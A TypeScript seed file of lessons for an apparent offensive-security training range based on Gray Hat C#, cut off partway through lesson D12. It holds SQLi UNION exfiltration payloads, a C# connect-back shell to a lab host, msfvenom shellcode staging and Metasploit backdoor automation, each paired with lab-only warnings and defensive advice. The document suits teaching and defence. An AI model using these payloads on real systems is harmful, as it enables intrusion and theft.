import type { Atom, Chapter, Lesson } from "../types";

/* ════════════════════════════════════════════════════════════════════
   SEED — Gray Hat C#, Ch.1–14 (RangeForge Path D, PROJECT_PROMPT §13).
   Mirrors black-hat-bash structure: one Chapter + one four-beat Lesson +
   2–4 Atoms per module (D1..D14). Every offensive atom carries a
   mandatory mitigation note (§5.1 Defend beat / §4.7 Path G mirror);
   post-exploitation / payload / RPC-driven exploit atoms set ethics.
   All targets are the synthetic lab (172.16.10.0/24, 10.1.0.0/24,
   BadStore, WarFTPD, Metasploitable 2, DVGA). Never a real host.
   ════════════════════════════════════════════════════════════════════ */

export const csharpChapters: Chapter[] = [
  { id: "gh-cs-c1", bookSlug: "gray-hat-csharp", number: 1, order: 1, title: "C# Crash Course", summary: "OOP, interfaces, delegates, P/Invoke (DllImport), IDisposable, building cross-platform under Mono mcs.", lessonIds: ["D1"] },
  { id: "gh-cs-c2", bookSlug: "gray-hat-csharp", number: 2, order: 2, title: "Fuzzing & Exploiting XSS and SQLi", summary: "GET/POST/JSON fuzzers over raw sockets, taint markers, UNION column balancing, Boolean-blind extraction.", lessonIds: ["D2"] },
  { id: "gh-cs-c3", bookSlug: "gray-hat-csharp", number: 3, order: 3, title: "Fuzzing SOAP Endpoints", summary: "WSDL parsing via XPath, per-binding request generation, GUID taint markers, LINQ-to-XML SOAP envelopes.", lessonIds: ["D3"] },
  { id: "gh-cs-c4", bookSlug: "gray-hat-csharp", number: 4, order: 4, title: "Writing Connect-Back, Bind, and Metasploit Payloads", summary: "Connect-back / bind / UDP shells, msfvenom shellcode, VirtualAlloc + Marshal + delegate, posix_memalign/mprotect.", lessonIds: ["D4"] },
  { id: "gh-cs-c5", bookSlug: "gray-hat-csharp", number: 5, order: 5, title: "Automating Nessus", summary: "REST token auth, session/manager pattern, scan create/launch/poll, SSL-cert callback, JSON result parsing.", lessonIds: ["D5"] },
  { id: "gh-cs-c6", bookSlug: "gray-hat-csharp", number: 6, order: 6, title: "Automating Nexpose", summary: "XML-over-HTTP API, site create/scan, multipart PDF report download, Mono TLS workaround.", lessonIds: ["D6"] },
  { id: "gh-cs-c7", bookSlug: "gray-hat-csharp", number: 7, order: 7, title: "Automating OpenVAS", summary: "OMP over raw TLS sockets via SslStream, framed-XML parsing, target/task creation, progress polling.", lessonIds: ["D7"] },
  { id: "gh-cs-c8", bookSlug: "gray-hat-csharp", number: 8, order: 8, title: "Automating Cuckoo Sandbox", summary: "REST-JSON sandbox API, multipart file upload, submit + poll, report retrieval (EICAR / defanged only).", lessonIds: ["D8"] },
  { id: "gh-cs-c9", bookSlug: "gray-hat-csharp", number: 9, order: 9, title: "Automating sqlmap", summary: "sqlmap REST-JSON API, task create / option set, scan poll, fuzzer→sqlmap auto-pivot.", lessonIds: ["D9"] },
  { id: "gh-cs-c10", bookSlug: "gray-hat-csharp", number: 10, order: 10, title: "Automating ClamAV", summary: "libclamav P/Invoke engine lifecycle, bitmask scan options, clamd TCP daemon, EICAR test file.", lessonIds: ["D10"] },
  { id: "gh-cs-c11", bookSlug: "gray-hat-csharp", number: 11, order: 11, title: "Automating Metasploit", summary: "MSGPACK RPC, auth token, module exec, Unreal IRCd backdoor exploit, reading a root shell.", lessonIds: ["D11"] },
  { id: "gh-cs-c12", bookSlug: "gray-hat-csharp", number: 12, order: 12, title: "Automating Arachni", summary: "REST + MSGPACK RPC, dispatcher instances, live issue digests, --checks xss*,sql*.", lessonIds: ["D12"] },
  { id: "gh-cs-c13", bookSlug: "gray-hat-csharp", number: 13, order: 13, title: "Decompiling and Reversing Managed Assemblies", summary: "Mono.Cecil, ICSharpCode.Decompiler, monodis --userstrings/--method; building a dirty decompiler.", lessonIds: ["D13"] },
  { id: "gh-cs-c14", bookSlug: "gray-hat-csharp", number: 14, order: 14, title: "Reading Offline Registry Hives", summary: "regf header, nk/vk/ri/lf/lh cell parsing, boot-key descramble (JD/Skew1/GBG/Data).", lessonIds: ["D14"] },
];

export const csharpLessons: Lesson[] = [
  {
    id: "D1",
    chapterId: "gh-cs-c1",
    moduleCode: "D1",
    order: 1,
    title: "C# Crash Course",
    summary: "OOP, interfaces, delegates and P/Invoke — the substrate that lets managed C# reach into native libraries on Linux via Mono.",
    atomIds: ["d1-iface", "d1-pinvoke", "d1-idisposable", "d1-mcs"],
    beats: {
      concept: {
        heading: "Managed code that reaches native via P/Invoke",
        body: "C# gives you classes, interfaces and <span class=\"mono\">delegate</span> function pointers, but the offensive superpower is <span class=\"mono\">P/Invoke</span> — <span class=\"mono\">[DllImport]</span> lets managed code call unmanaged exports like <span class=\"mono\">user32!MessageBox</span> on Windows or <span class=\"mono\">libc!printf</span> on Linux. The same tool then runs cross-platform under Mono. <span class=\"mono\">IDisposable</span> + <span class=\"mono\">using</span> deterministically release unmanaged handles you allocate.",
      },
      manualDo: {
        heading: "DllImport a native export by hand",
        body: "Declare the unmanaged signature and call it. On Linux under Mono this binds to <span class=\"mono\">libc</span>; the same source binds to <span class=\"mono\">user32</span> on Windows for a MessageBox.",
        block: { lang: "csharp", label: "Program.cs", code: "using System.Runtime.InteropServices;\nclass P {\n  [DllImport(\"libc\")] static extern int printf(string f);\n  static void Main() => printf(\"hello from native\\n\");\n}" },
      },
      automate: {
        heading: "Compile cross-platform with Mono mcs",
        body: "Wrap the build so the same source compiles to a portable assembly with the Mono C# compiler, then run it under the Mono runtime — no Visual Studio required.",
        block: { lang: "bash", code: "mcs Program.cs -out:tool.exe\nmono tool.exe" },
      },
      defend: {
        heading: "Spotting P/Invoke-heavy managed binaries",
        body: "Assemblies that import <span class=\"mono\">VirtualAlloc</span>, <span class=\"mono\">kernel32</span> or <span class=\"mono\">libc</span> via P/Invoke are a red flag in otherwise managed code. Defenders enumerate an assembly's <span class=\"mono\">DllImport</span> attributes and flag native interop in untrusted .NET binaries.",
        callout: { kind: "defense", text: "Static-scan untrusted assemblies for DllImport / unmanaged exports; managed-only line-of-business code rarely needs raw native interop." },
      },
    },
  },
  {
    id: "D2",
    chapterId: "gh-cs-c2",
    moduleCode: "D2",
    order: 1,
    title: "Fuzzing & Exploiting XSS and SQLi",
    summary: "Build GET/POST/JSON fuzzers over raw sockets, taint with ' and <xss>, balance UNION columns, then extract data with Boolean-blind logic against BadStore.",
    atomIds: ["d2-getfuzz", "d2-union", "d2-blind", "d2-xsstaint"],
    beats: {
      concept: {
        heading: "Fuzz, observe, then weaponize",
        body: "A fuzzer mutates each parameter with a taint marker — a lone <span class=\"mono\">'</span> for SQLi, a <span class=\"mono\">&lt;xss&gt;</span> string for reflected XSS — and watches the response for a SQL error or an un-encoded reflection. Confirmed SQLi is escalated two ways: a <span class=\"mono\">UNION</span> that balances the column count and exfiltrates with <span class=\"mono\">CONCAT</span>, or a Boolean-blind oracle built from <span class=\"mono\">RLIKE / CASE / ORD / MID</span>.",
      },
      manualDo: {
        heading: "Raw-socket GET fuzzer with a SQLi taint",
        body: "Send each request over a raw <span class=\"mono\">TcpClient</span> stream so you control the exact bytes, inject a single quote, and grep the response for a database error string.",
        block: { lang: "csharp", label: "Fuzzer.cs", code: "var req = $\"GET /cgi-bin/badstore.cgi?searchquery={taint}&action=search HTTP/1.1\\r\\nHost: 172.16.10.20\\r\\nConnection: close\\r\\n\\r\\n\";\nstream.Write(Encoding.ASCII.GetBytes(req));\nif (resp.Contains(\"mysql_\") || resp.Contains(\"SQL syntax\")) Console.WriteLine(\"SQLi: \" + taint);" },
        callout: { kind: "danger", text: "Aggressive fuzzing can corrupt or DoS a target DB — BadStore in the lab only, never a system you do not own or are not authorized to test." },
      },
      automate: {
        heading: "Balance the UNION and pull the schema",
        body: "Increment the column count until the error clears, then drop <span class=\"mono\">CONCAT</span> data into the reflected column. A regex over the body lifts the exfiltrated rows automatically.",
        block: { lang: "csharp", code: "// add columns until no error, then exfil\nstring inj = \"' UNION SELECT 1,CONCAT(login,0x3a,passwd),3,4,5 FROM userdb-- -\";\nvar m = Regex.Matches(body, @\"([\\w.]+):([0-9a-f]{32})\");\nforeach (Match x in m) Console.WriteLine(x.Value);" },
      },
      defend: {
        heading: "Stopping injection at the boundary",
        body: "Parameterized queries make the UNION and blind oracles impossible because user input never reaches the SQL parser as code. Output-encoding on reflection neutralizes the <span class=\"mono\">&lt;xss&gt;</span> taint, and a WAF flags repeated single-quote / UNION / RLIKE patterns from one source.",
        callout: { kind: "defense", text: "Prepared statements + context-aware output encoding kill both classes; alert on bursts of ' / UNION SELECT / RLIKE in query strings." },
      },
    },
  },
  {
    id: "D3",
    chapterId: "gh-cs-c3",
    moduleCode: "D3",
    order: 1,
    title: "Fuzzing SOAP Endpoints",
    summary: "Parse a WSDL with XPath, generate a request per binding/operation, seed each parameter with a GUID taint, and build SOAP envelopes with LINQ-to-XML to find SQLi.",
    atomIds: ["d3-wsdl", "d3-soapenv", "d3-soapfuzz"],
    beats: {
      concept: {
        heading: "The WSDL is the attack surface map",
        body: "A SOAP service publishes its operations, bindings and parameter types in a <span class=\"mono\">WSDL</span> document. Parsing it with <span class=\"mono\">XPath</span> over an <span class=\"mono\">XmlDocument</span> yields every operation and the parameters you must fuzz. Each parameter gets a unique <span class=\"mono\">GUID</span> marker so a reflected value is unambiguous in the response.",
      },
      manualDo: {
        heading: "Walk the WSDL with XPath",
        body: "Select every operation node and read its input message parts. This is the library that drives per-binding request generation.",
        block: { lang: "csharp", label: "WSDLParser.cs", code: "var doc = new XmlDocument(); doc.Load(wsdlUrl);\nvar ns = new XmlNamespaceManager(doc.NameTable);\nns.AddNamespace(\"wsdl\", \"http://schemas.xmlsoap.org/wsdl/\");\nforeach (XmlNode op in doc.SelectNodes(\"//wsdl:operation\", ns))\n  Console.WriteLine(op.Attributes[\"name\"].Value);" },
      },
      automate: {
        heading: "Generate a SOAP envelope and fuzz it",
        body: "Build the envelope with LINQ-to-XML, substitute a SQLi taint into one parameter, POST it, and inspect the SOAP fault / body for a database error.",
        block: { lang: "csharp", code: "var env = new XElement(soap + \"Envelope\",\n  new XElement(soap + \"Body\",\n    new XElement(op, new XElement(param, \"'\"))));\nvar resp = http.Post(endpoint, env.ToString(), \"text/xml\");\nif (resp.Contains(\"SQLException\") || resp.Contains(\"SQL syntax\")) Console.WriteLine(\"SOAP SQLi in \" + param);" },
        callout: { kind: "danger", text: "Fuzz only the lab SOAP endpoint — malformed envelopes can crash fragile services. Authorized targets only." },
      },
      defend: {
        heading: "Hardening the SOAP service",
        body: "Schema-validate every inbound envelope against the WSDL/XSD so unexpected payloads are rejected before they hit business logic, and parameterize the backend queries. Repeated GUID-tagged or single-quote-laden bodies are an obvious fuzzing signature.",
        callout: { kind: "defense", text: "Enforce strict XSD validation at the SOAP boundary + parameterized backend queries; alert on malformed-envelope and SOAP-fault spikes." },
      },
    },
  },
  {
    id: "D4",
    chapterId: "gh-cs-c4",
    moduleCode: "D4",
    order: 1,
    title: "Writing Connect-Back, Bind, and Metasploit Payloads",
    summary: "Connect-back / bind / UDP command shells, msfvenom shellcode, and a runner that maps RWX memory with VirtualAlloc + Marshal + a delegate (or posix_memalign/mprotect on Linux).",
    atomIds: ["d4-connectback", "d4-bind", "d4-runner", "d4-msfvenom"],
    beats: {
      concept: {
        heading: "Three shell shapes and a shellcode runner",
        body: "A connect-back shell dials home so it survives NAT; a bind shell listens on the victim; a UDP shell trades reliability for stealth. Beyond text shells, a runner stages raw <span class=\"mono\">msfvenom</span> shellcode: allocate RWX memory with <span class=\"mono\">VirtualAlloc</span>, copy bytes in with <span class=\"mono\">Marshal.Copy</span>, then cast the region to a <span class=\"mono\">delegate</span> and invoke it — on Linux you swap to <span class=\"mono\">posix_memalign</span> + <span class=\"mono\">mprotect</span>.",
      },
      manualDo: {
        heading: "Connect-back command shell",
        body: "Open a TCP stream back to the operator, hand its read/write ends to a shell process, and you have an interactive session through outbound-only firewalls.",
        block: { lang: "csharp", label: "ConnectBack.cs", code: "var c = new TcpClient(\"172.16.10.5\", 4444);\nvar s = c.GetStream();\nvar p = new Process();\np.StartInfo = new ProcessStartInfo(\"/bin/bash\"){ RedirectStandardInput=true, RedirectStandardOutput=true, UseShellExecute=false };\np.Start();\n// pump s <-> p.StandardInput/Output" },
        callout: { kind: "danger", text: "Live payloads execute attacker-controlled code. Run only against Metasploitable 2 / the lab range you are authorized to test." },
      },
      automate: {
        heading: "Stage msfvenom shellcode in RWX memory",
        body: "Generate position-independent shellcode with msfvenom, then the C# runner allocates executable memory, marshals the bytes in, and calls into them through a delegate.",
        block: { lang: "bash", code: "msfvenom -p linux/x64/exec CMD=id -f csharp -o sc.cs\n# runner: VirtualAlloc(0,len,0x3000,0x40) -> Marshal.Copy -> delegate()" },
      },
      defend: {
        heading: "Catching shells and RWX staging",
        body: "Outbound connections from server processes to high ports, and any allocation of RWX memory followed by execution, are strong EDR signals. Egress filtering blocks connect-back, and W^X / DEP plus blocking RWX allocations defeats the runner.",
        callout: { kind: "defense", text: "Default-deny egress + EDR on RWX VirtualAlloc/mprotect-then-execute; alert on server processes spawning /bin/bash or cmd.exe." },
      },
    },
  },
  {
    id: "D5",
    chapterId: "gh-cs-c5",
    moduleCode: "D5",
    order: 1,
    title: "Automating Nessus",
    summary: "Authenticate to the Nessus REST API for a token, build a Session/Manager pair, then create, launch and poll a scan and parse the JSON results.",
    atomIds: ["d5-session", "d5-scan", "d5-results"],
    beats: {
      concept: {
        heading: "Session holds the token, Manager drives the workflow",
        body: "The book's reusable pattern splits transport from logic: a <span class=\"mono\">NessusSession</span> authenticates to <span class=\"mono\">/session</span>, stores the X-Cookie token and overrides the SSL-cert callback so the self-signed lab cert is accepted; a <span class=\"mono\">NessusManager</span> wraps the REST endpoints for create / launch / poll. Results come back as JSON you deserialize.",
      },
      manualDo: {
        heading: "Get a token, accept the self-signed cert",
        body: "POST credentials to <span class=\"mono\">/session</span> and capture the token, overriding certificate validation so Mono's HttpWebRequest trusts the lab Nessus host.",
        block: { lang: "csharp", label: "NessusSession.cs", code: "ServicePointManager.ServerCertificateValidationCallback = (s,c,ch,e) => true;\nvar body = \"{\\\"username\\\":\\\"admin\\\",\\\"password\\\":\\\"lab\\\"}\";\nvar json = Post(\"https://172.16.10.30:8834/session\", body);\nToken = JObject.Parse(json)[\"token\"].ToString();" },
      },
      automate: {
        heading: "Create, launch, and poll to completion",
        body: "The Manager creates a scan from a template, launches it, then polls <span class=\"mono\">/scans/{id}</span> until the status is <span class=\"mono\">completed</span> before pulling results.",
        block: { lang: "csharp", code: "var id = mgr.CreateScan(\"basic\", \"172.16.10.0/24\");\nmgr.Launch(id);\nwhile (mgr.Status(id) != \"completed\") Thread.Sleep(5000);\nforeach (var v in mgr.Results(id)) Console.WriteLine(v.PluginName);" },
      },
      defend: {
        heading: "Scanner traffic is loud by design",
        body: "An authenticated Nessus scan generates a recognizable burst of plugin probes from the scanner's IP. Defenders allowlist sanctioned scanner sources and alert on scans launched outside change windows or via the API token.",
        callout: { kind: "defense", text: "Allowlist sanctioned scanner IPs and audit API-token session creation; out-of-window scan launches should page the blue team." },
      },
    },
  },
  {
    id: "D6",
    chapterId: "gh-cs-c6",
    moduleCode: "D6",
    order: 1,
    title: "Automating Nexpose",
    summary: "Drive Nexpose's XML-over-HTTP API to create a site and scan, then download a multipart PDF report, working around Mono's TLS quirks.",
    atomIds: ["d6-session", "d6-site", "d6-report"],
    beats: {
      concept: {
        heading: "An XML-RPC dialect over HTTPS",
        body: "Nexpose speaks an XML API: each request is an XML document POSTed to the API endpoint, and the response is XML you parse with <span class=\"mono\">XmlDocument</span>/XPath. A <span class=\"mono\">NexposeSession</span> logs in for a <span class=\"mono\">session-id</span>; a <span class=\"mono\">NexposeManager</span> issues site-create, scan and report requests. Mono needs a TLS workaround to negotiate with the appliance.",
      },
      manualDo: {
        heading: "Log in and create a site",
        body: "POST a <span class=\"mono\">LoginRequest</span> to obtain the session id, then a <span class=\"mono\">SiteSaveRequest</span> defining the lab scan range.",
        block: { lang: "csharp", label: "NexposeManager.cs", code: "var login = \"<LoginRequest user-id='admin' password='lab' />\";\nvar sid = XDocument.Parse(Post(login)).Root.Attribute(\"session-id\").Value;\nvar site = $\"<SiteSaveRequest session-id='{sid}'><Site><Hosts><range from='172.16.10.1' to='172.16.10.254'/></Hosts></Site></SiteSaveRequest>\";\nPost(site);" },
      },
      automate: {
        heading: "Scan, then pull the multipart PDF report",
        body: "Kick the site scan and, once finished, request a PDF report; the response is a multipart body from which you extract and write the PDF bytes.",
        block: { lang: "csharp", code: "mgr.ScanSite(siteId);\nvar multipart = mgr.GenerateReport(siteId, \"pdf\");\nFile.WriteAllBytes(\"nexpose.pdf\", ExtractPdfPart(multipart));" },
      },
      defend: {
        heading: "Treat report exfil as a signal too",
        body: "API logins from new hosts and bulk report generation can indicate an attacker abusing the scanner's own credentials. Audit session creation and report downloads, and pin the appliance to known operator hosts.",
        callout: { kind: "defense", text: "Audit Nexpose API session-id issuance and report downloads; restrict the API to known operator hosts and rotate appliance creds." },
      },
    },
  },
  {
    id: "D7",
    chapterId: "gh-cs-c7",
    moduleCode: "D7",
    order: 1,
    title: "Automating OpenVAS",
    summary: "Speak OMP over a raw TLS socket with SslStream, frame and parse XML, create a target and task, and poll progress to completion.",
    atomIds: ["d7-sslstream", "d7-task", "d7-poll"],
    beats: {
      concept: {
        heading: "OMP is XML over a raw TLS socket",
        body: "Unlike the HTTP APIs, OpenVAS's <span class=\"mono\">OMP</span> protocol runs directly over TLS: you wrap a <span class=\"mono\">TcpClient</span> in an <span class=\"mono\">SslStream</span>, write framed XML commands and read framed XML responses. An <span class=\"mono\">OpenVASSession</span> authenticates and holds the stream; an <span class=\"mono\">OpenVASManager</span> issues <span class=\"mono\">create_target</span> / <span class=\"mono\">create_task</span> / <span class=\"mono\">start_task</span>.",
      },
      manualDo: {
        heading: "Authenticate over SslStream",
        body: "Establish the TLS stream, send an <span class=\"mono\">&lt;authenticate&gt;</span> command, and read the response status off the framed XML.",
        block: { lang: "csharp", label: "OpenVASSession.cs", code: "var tcp = new TcpClient(\"172.16.10.31\", 9390);\nvar ssl = new SslStream(tcp.GetStream(), false, (s,c,ch,e) => true);\nssl.AuthenticateAsClient(\"openvas\");\nWrite(ssl, \"<authenticate><credentials><username>admin</username><password>lab</password></credentials></authenticate>\");\nConsole.WriteLine(Read(ssl));" },
      },
      automate: {
        heading: "Create target + task and poll progress",
        body: "Register the lab range as a target, build a task against it, start it, and poll <span class=\"mono\">get_tasks</span> until progress hits 100.",
        block: { lang: "csharp", code: "var tid = mgr.CreateTarget(\"172.16.10.0/24\");\nvar task = mgr.CreateTask(tid);\nmgr.StartTask(task);\nwhile (mgr.Progress(task) < 100) Thread.Sleep(5000);" },
      },
      defend: {
        heading: "Detecting OMP automation",
        body: "OMP authentications and the scanner's probe burst are observable; defenders allowlist the scanner host on port 9390 and alert on OMP logins from unexpected sources. The scan traffic itself trips the same connection-rate IDS rules as any vuln scan.",
        callout: { kind: "defense", text: "Restrict OMP (9390) to the scanner host, alert on unexpected authenticate commands, and rate-flag the scan probe burst." },
      },
    },
  },
  {
    id: "D8",
    chapterId: "gh-cs-c8",
    moduleCode: "D8",
    order: 1,
    title: "Automating Cuckoo Sandbox",
    summary: "Use Cuckoo's REST-JSON API to upload a sample as multipart, submit and poll the analysis, and retrieve the report — defanged EICAR samples only.",
    atomIds: ["d8-session", "d8-submit", "d8-report"],
    beats: {
      concept: {
        heading: "Submit a sample, poll the verdict",
        body: "Cuckoo exposes a REST-JSON API: a <span class=\"mono\">CuckooSession</span> wraps the base URL and a <span class=\"mono\">CuckooManager</span> uploads a file via a multipart <span class=\"mono\">/tasks/create/file</span> POST, then polls <span class=\"mono\">/tasks/view/{id}</span> until the status is <span class=\"mono\">reported</span>. In RangeForge you only ever submit the harmless <span class=\"mono\">EICAR</span> test string or defanged samples.",
      },
      manualDo: {
        heading: "Multipart upload an EICAR sample",
        body: "Build a multipart form body with the EICAR test file and POST it to the create endpoint; the JSON response carries the task id.",
        block: { lang: "csharp", label: "CuckooManager.cs", code: "var form = new MultipartFormDataContent();\nform.Add(new ByteArrayContent(File.ReadAllBytes(\"eicar.com\")), \"file\", \"eicar.com\");\nvar json = http.PostAsync(\"http://172.16.10.40:8090/tasks/create/file\", form).Result;\nvar taskId = (int)JObject.Parse(ReadJson(json))[\"task_id\"];" },
        callout: { kind: "note", text: "Only the standard EICAR string or defanged samples are permitted — RangeForge never detonates live malware." },
      },
      automate: {
        heading: "Poll then pull the report",
        body: "Wait until the task reports, then GET the JSON report and read out the signatures the sandbox flagged.",
        block: { lang: "csharp", code: "while (mgr.Status(taskId) != \"reported\") Thread.Sleep(5000);\nvar rpt = mgr.Report(taskId);\nforeach (var sig in rpt[\"signatures\"]) Console.WriteLine(sig[\"name\"]);" },
      },
      defend: {
        heading: "Sandboxing is itself a defense",
        body: "This whole module is blue-team tooling: detonating suspicious files in Cuckoo to extract IOCs and signatures feeds detection. Operationally, gate sandbox submissions and watch for evasion (sleep loops, VM checks) in the reports.",
        callout: { kind: "defense", text: "Pipe Cuckoo signatures/IOCs into detection; flag samples that sleep or fingerprint the VM as sandbox-evasion candidates." },
      },
    },
  },
  {
    id: "D9",
    chapterId: "gh-cs-c9",
    moduleCode: "D9",
    order: 1,
    title: "Automating sqlmap",
    summary: "Drive the sqlmap REST-JSON API to create a task, set options and poll a scan, then auto-pivot a confirmed hit from your own fuzzer straight into sqlmap.",
    atomIds: ["d9-session", "d9-task", "d9-pivot"],
    beats: {
      concept: {
        heading: "sqlmap as a service you orchestrate",
        body: "Running <span class=\"mono\">sqlmapapi -s</span> exposes a REST-JSON API: a <span class=\"mono\">SqlmapSession</span> hits <span class=\"mono\">/task/new</span> for a task id, a <span class=\"mono\">SqlmapManager</span> sets options via <span class=\"mono\">/option/{id}/set</span>, starts the scan with <span class=\"mono\">/scan/{id}/start</span>, and polls <span class=\"mono\">/scan/{id}/status</span>. The payoff is auto-pivot: a URL your D2 fuzzer flagged is handed straight to sqlmap.",
      },
      manualDo: {
        heading: "New task, set the target URL",
        body: "Create a task and push the suspect URL plus options into it before starting the scan.",
        block: { lang: "csharp", label: "SqlmapManager.cs", code: "var id = JObject.Parse(Get(\"http://172.16.10.20:8775/task/new\"))[\"taskid\"].ToString();\nPost($\"/option/{id}/set\", \"{\\\"url\\\":\\\"http://172.16.10.20/cgi-bin/badstore.cgi?searchquery=1\\\"}\");\nGet($\"/scan/{id}/start\");" },
        callout: { kind: "danger", text: "Automated SQLi exploitation can dump and alter databases. BadStore in the lab only — never an unauthorized target." },
      },
      automate: {
        heading: "Fuzzer → sqlmap auto-pivot",
        body: "When the fuzzer's taint check fires, feed that exact URL into the Manager and poll until sqlmap confirms the injection and enumerates the DBMS.",
        block: { lang: "csharp", code: "if (fuzzer.IsVulnerable(url)) {\n  var t = sqlmap.NewTask(); sqlmap.SetUrl(t, url); sqlmap.Start(t);\n  while (sqlmap.Status(t) != \"terminated\") Thread.Sleep(3000);\n  Console.WriteLine(sqlmap.Data(t));\n}" },
      },
      defend: {
        heading: "sqlmap has a loud fingerprint",
        body: "sqlmap's payloads (heavy use of <span class=\"mono\">AND 1=1</span>, time-based <span class=\"mono\">SLEEP</span>, characteristic User-Agent and parameter mutation rate) are easy to signature. Parameterized queries defeat it outright; a WAF and DB anomaly detection catch the attempt.",
        callout: { kind: "defense", text: "Parameterized queries neutralize sqlmap; WAF signatures on its UA/payload patterns and DB anomaly alerts catch the run." },
      },
    },
  },
  {
    id: "D10",
    chapterId: "gh-cs-c10",
    moduleCode: "D10",
    order: 1,
    title: "Automating ClamAV",
    summary: "P/Invoke libclamav to manage the engine lifecycle and scan with bitmask options, or talk to the clamd TCP daemon — validated with the EICAR test file.",
    atomIds: ["d10-engine", "d10-scan", "d10-clamd"],
    beats: {
      concept: {
        heading: "Two ways to call ClamAV from C#",
        body: "You can P/Invoke <span class=\"mono\">libclamav</span> directly — <span class=\"mono\">cl_init</span>, <span class=\"mono\">cl_engine_new</span>, load signatures, <span class=\"mono\">cl_engine_compile</span>, then <span class=\"mono\">cl_scanfile</span> with a scan-options bitmask — or you can connect to the <span class=\"mono\">clamd</span> TCP daemon and send <span class=\"mono\">SCAN</span> commands. The EICAR string is the safe positive that proves both paths work.",
      },
      manualDo: {
        heading: "P/Invoke the engine lifecycle",
        body: "Initialize libclamav, build and compile an engine, then scan a file; the return code tells you clean vs virus and the out-param names the signature.",
        block: { lang: "csharp", label: "ClamEngine.cs", code: "[DllImport(\"libclamav\")] static extern int cl_init(uint opts);\n[DllImport(\"libclamav\")] static extern IntPtr cl_engine_new();\n[DllImport(\"libclamav\")] static extern int cl_scanfile(string f, ref IntPtr name, ref ulong scanned, IntPtr eng, ref ulong opts);\ncl_init(0);\nvar eng = cl_engine_new(); // load+compile, then:\nint rc = cl_scanfile(\"eicar.com\", ref vname, ref n, eng, ref scanOpts);" },
      },
      automate: {
        heading: "Or drive the clamd daemon over TCP",
        body: "Connect to clamd, issue a <span class=\"mono\">SCAN</span> for a path, and read back the FOUND/OK verdict — no native bindings required, ideal for a managed agent.",
        block: { lang: "csharp", code: "var c = new TcpClient(\"172.16.10.41\", 3310);\nWrite(c, \"SCAN /samples/eicar.com\\n\");\nConsole.WriteLine(Read(c)); // \"... Eicar-Test-Signature FOUND\"" },
      },
      defend: {
        heading: "AV automation is defensive plumbing",
        body: "This module builds detection: wiring ClamAV into upload pipelines and file servers. Keep signatures fresh with <span class=\"mono\">freshclam</span>, scan on write, and alert on any FOUND verdict — while remembering signature AV alone misses packed/obfuscated payloads.",
        callout: { kind: "defense", text: "Scan-on-write with current ClamAV signatures and alert on FOUND; layer behavioral detection since signature AV misses obfuscated samples." },
      },
    },
  },
  {
    id: "D11",
    chapterId: "gh-cs-c11",
    moduleCode: "D11",
    order: 1,
    title: "Automating Metasploit",
    summary: "Speak Metasploit's MSGPACK RPC, authenticate for a token, run the Unreal IRCd backdoor module against Metasploitable 2, and read the resulting root shell.",
    atomIds: ["d11-session", "d11-exploit", "d11-shell"],
    beats: {
      concept: {
        heading: "MSGPACK RPC drives the framework",
        body: "<span class=\"mono\">msfrpcd</span> exposes the framework over MSGPACK-RPC: a <span class=\"mono\">MetasploitSession</span> calls <span class=\"mono\">auth.login</span> for a token, and a <span class=\"mono\">MetasploitManager</span> sets module options and calls <span class=\"mono\">module.execute</span>. The lab objective is the <span class=\"mono\">unix/irc/unreal_ircd_3281_backdoor</span> module against Metasploitable 2, which yields a root session.",
      },
      manualDo: {
        heading: "Authenticate over MSGPACK RPC",
        body: "Serialize an <span class=\"mono\">auth.login</span> call with MSGPACK, POST it to the RPC endpoint, and pull the token from the deserialized response.",
        block: { lang: "csharp", label: "MetasploitSession.cs", code: "var req = Pack(\"auth.login\", \"msf\", \"lab\");\nvar resp = Unpack(http.Post(\"http://172.16.10.50:55553/api/\", req));\nToken = resp[\"token\"];" },
        callout: { kind: "danger", text: "This module pops a real root shell on the target. Metasploitable 2 in the isolated lab only — never an unauthorized host." },
      },
      automate: {
        heading: "Run the UnrealIRCd backdoor and read the shell",
        body: "Set RHOST/payload on the backdoor module, execute it, then read from the resulting session to confirm <span class=\"mono\">id</span> returns uid=0.",
        block: { lang: "csharp", code: "mgr.ModuleSet(\"RHOST\", \"172.16.10.51\");\nvar job = mgr.Execute(\"exploit\", \"unix/irc/unreal_ircd_3281_backdoor\");\nvar sid = mgr.WaitSession();\nmgr.SessionWrite(sid, \"id\\n\");\nConsole.WriteLine(mgr.SessionRead(sid)); // uid=0(root)" },
      },
      defend: {
        heading: "Detecting the backdoor exploit",
        body: "The UnrealIRCd 3.2.8.1 backdoor is a known-CVE; patching or removing the trojaned daemon closes it. The exploit produces an anomalous outbound shell and an IRC payload signature that IDS rules and EDR catch.",
        callout: { kind: "defense", text: "Patch/replace the trojaned UnrealIRCd, IDS-signature the backdoor trigger string, and EDR-alert on an IRC daemon spawning a shell." },
      },
    },
  },
  {
    id: "D12",
    chapterId: "gh-cs-c12",
    moduleCode: "D12",
    order: 1,
    title: "Automating Arachni",
    summary: "Drive Arachni through its REST API and MSGPACK RPC dispatcher: spin instances, scope checks to xss*,sql*, and stream live issue digests.",
    atomIds: ["d12-rest", "d12-dispatch", "d12-issues"],
    beats: {
      concept: {
        heading: "Two transports, one scanner",
        body: "Arachni offers a simple <span class=\"mono\">REST</span> service and a more powerful <span class=\"mono\">MSGPACK RPC</span> dispatcher that hands out scanner instances. An <span class=\"mono\">ArachniHTTP</span> manager wraps the REST scans while an <span class=\"mono\">ArachniRPC</span> manager talks to the dispatcher; either way you scope the run with <span class=\"mono\">--checks xss*,sql*</span> and pull live issue digests as they are found.",
      },
      manualDo: {
        heading: "Start a scoped REST scan",
        body: "POST a scan definition limiting checks to the XSS and SQLi families against the lab DVGA target, and capture the returned scan id.",
        block: { lang: "csharp", label: "ArachniHTTP.cs", code: "var def = \"{\\\"url\\\":\\\"http://172.16.10.60\\\",\\\"checks\\\":[\\\"xss*\\\",\\\"sql*\\\"]}\";\nvar id = JObject.Parse(http.Post(\"http://172.16.10.60:7331/scans\", def))[\"id\"].ToString();" },
        callout: { kind: "danger", text: "Active web scanning submits live payloads. DVGA / the lab range only, with authorization." },
      },
      automate: {
        heading: "Dispatch an RPC instance and stream issues",
        body: "Ask the dispatcher for an instance over MSGPACK RPC, run the scan, and poll the issue digests as the scanner discovers findings in real time.",
        block: { lang: "csharp", code: "var inst = rpc.DispatcherDispatch();\nrpc.ServiceScan(inst, target, checks);\nwhile (rpc.Busy(inst))\n  foreach (var d in rpc.IssueDigests(inst)) Console.WriteLine(d[\"name\"] + \" @ \" + d[\"vector\"]);" },
      },
      defend: {
        heading: "Active-scan noise is detectable",
